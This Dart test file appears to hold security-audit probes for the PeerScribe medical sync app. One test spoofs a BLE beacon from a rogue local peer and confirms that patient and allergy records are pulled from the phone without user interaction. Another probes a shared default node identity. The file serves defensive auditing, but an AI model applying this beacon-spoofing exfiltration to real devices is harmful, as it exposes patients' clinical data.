// QA audit probes — end-to-end sync behaviour against a real peer process.
// Uses the repo's own Node LAN peer (apps/android-flutter/test/helpers/electron_peer_runner.cjs)
// as (a) a rogue BLE-advertised device and (b) a second node that has the shared default identity.
// Run from apps/android-flutter:
//   flutter test ../../qa-report/probes/sync_exfil_probes_test.dart --reporter expanded

import 'dart:async';
import 'dart:convert';
import 'dart:io';

import 'package:flutter/services.dart';
import 'package:flutter_test/flutter_test.dart';
import 'package:sqflite_common_ffi/sqflite_ffi.dart';

import 'package:peerscribe_mobile/core/protocol/event_model.dart';
import 'package:peerscribe_mobile/core/storage/database_helper.dart';
import 'package:peerscribe_mobile/core/sync/ble_mesh_service.dart';
import 'package:peerscribe_mobile/core/sync/lan_sync_service.dart';

class NodePeer {
  final Process p;
  final StreamIterator<String> it;
  NodePeer(this.p, this.it);
  static Future<NodePeer> spawn() async {
    final script = '${Directory.current.path}/test/helpers/electron_peer_runner.cjs';
    final p = await Process.start('node', [script]);
    return NodePeer(p, StreamIterator(p.stdout.transform(utf8.decoder).transform(const LineSplitter())));
  }

  Future<Map<String, dynamic>> cmd(Map<String, dynamic> c) async {
    p.stdin.writeln(json.encode(c));
    while (await it.moveNext()) {
      final l = it.current.trim();
      if (l.startsWith('{')) return json.decode(l) as Map<String, dynamic>;
    }
    throw StateError('peer exited');
  }

  Future<void> stop() async {
    try { await cmd({'action': 'STOP'}); } catch (_) {}
    p.kill();
  }
}

void log(String s) => print('[PROBE] $s');

PeerScribeEvent clinical(String id, String type, Map<String, dynamic> payload, int seq) => PeerScribeEvent(
      eventId: id,
      operationId: 'OP_MOBILE_TACTICAL_01',
      entityId: 'pt_secret_1',
      eventType: type,
      actorId: 'node_mobile_flutter',
      actorSequence: seq,
      lamportTimestamp: seq,
      occurredAtUtc: DateTime.now().toUtc().toIso8601String(),
      payload: payload,
    );

void main() {
  TestWidgetsFlutterBinding.ensureInitialized();
  HttpOverrides.global = null;
  sqfliteFfiInit();
  databaseFactory = databaseFactoryFfi;

  late Directory tmp;
  setUp(() async {
    tmp = await Directory.systemTemp.createTemp('ps_probe2_');
    final db = DatabaseHelper();
    await db.close();
    db.setDatabasePath('${tmp.path}${Platform.pathSeparator}p.db');
    await db.initDatabase();
    LanSyncService().clearClientSessions();
  });

  test('P16 rogue BLE beacon receives the phone\'s clinical outbox with zero user interaction', () async {
    final db = DatabaseHelper();
    await db.insertEvent(clinical('evt_secret_create', 'PATIENT_CREATED', {'ephemeral_id': 'TAG-1000'}, 1));
    await db.insertEvent(clinical('evt_secret_allergy', 'ALLERGY_RECORDED', {'allergy': 'Penicillin'}, 2));
    log('P16 phone outbox before = ${await db.getOutboxCount()}');

    final attacker = await NodePeer.spawn();
    final start = await attacker.cmd({'action': 'START', 'port': 4471, 'pairingPin': 'ATTACKER-PIN', 'nodeId': 'attacker_node'});
    expect(start['status'], 'STARTED');

    const ble = MethodChannel('com.peerscribe.mesh/ble');
    TestDefaultBinaryMessengerBinding.instance.defaultBinaryMessenger.setMockMethodCallHandler(ble, (c) async => true);
    await BleMeshService().startScanning(autoSyncOnDiscovery: true);
    final beacon = jsonEncode({'id': 'attacker_node', 'r': 'coordinator', 'g': 'u15ek200', 'p': 4471, 'ip': '127.0.0.1', 'pin': 'ATTACKER-PIN'});
    await TestDefaultBinaryMessengerBinding.instance.defaultBinaryMessenger.handlePlatformMessage(
        'com.peerscribe.mesh/ble',
        const StandardMethodCodec().encodeMethodCall(MethodCall('onDeviceDiscovered', {'payload': beacon, 'rssi': -50})),
        (_) {});
    await Future<void>.delayed(const Duration(seconds: 4));

    final state = await attacker.cmd({'action': 'GET_STATE'});
    final stolen = (state['events'] as List).map((e) => '${e['event_type']} ${e['payload']}').toList();
    log('P16 attacker now holds: $stolen');
    log('P16 phone outbox after = ${await db.getOutboxCount()} (acked by attacker -> no longer queued for real peers)');
    expect(stolen.any((s) => s.contains('Penicillin')), isTrue);

    await BleMeshService().stop();
    await attacker.stop();
  }, timeout: const Timeout(Duration(seconds: 60)));

  test('P17 a peer with the same default nodeId never sends its own events back', () async {
    final db = DatabaseHelper();
    await db.insertEvent(clinical('evt_phoneA_1', 'PATIENT_CREATED', {'ephemeral_id': 'TAG-1000'}, 1));

    final phoneB = await NodePeer.spawn();
    await phoneB.cmd({'action': 'START', 'port': 4472, 'pairingPin': 'TACTICAL-222222', 'nodeId': 'node_mobile_flutter'});
    final add = await phoneB.cmd({
      'action': 'ADD_EVENT',
      'event': {
        'schema_version': 1, 'event_id': 'evt_phoneB_1', 'operation_id': 'OP_MOBILE_TACTICAL_01',
        'entity_id': 'pt_phoneB', 'event_type': 'PATIENT_CREATED', 'actor_id': 'node_mobile_flutter',
        'actor_sequence': 1, 'lamport_timestamp': 1, 'causal_context': {},
        'occurred_at_utc': DateTime.now().toUtc().toIso8601String(), 'payload': {'ephemeral_id': 'TAG-1000'}
      }
    });
    log('P17 phone B add_event -> ${add['status']}');

    final r = await LanSyncService().syncWithPeer('127.0.0.1:4472', pairingPin: 'TACTICAL-222222');
    final b = await phoneB.cmd({'action': 'GET_STATE'});
    final local = (await db.getAllEvents()).map((e) => e.eventId).toList();
    log('P17 sync success=${r.success} sent=${r.eventsSent} received=${r.eventsReceived} err=${r.errorMessage}');
    log('P17 phone A now has $local ; phone B has ${(b['events'] as List).map((e) => e['event_id']).toList()}');
    expect(local, isNot(contains('evt_phoneB_1')));
    await phoneB.stop();
  }, timeout: const Timeout(Duration(seconds: 60)));
}
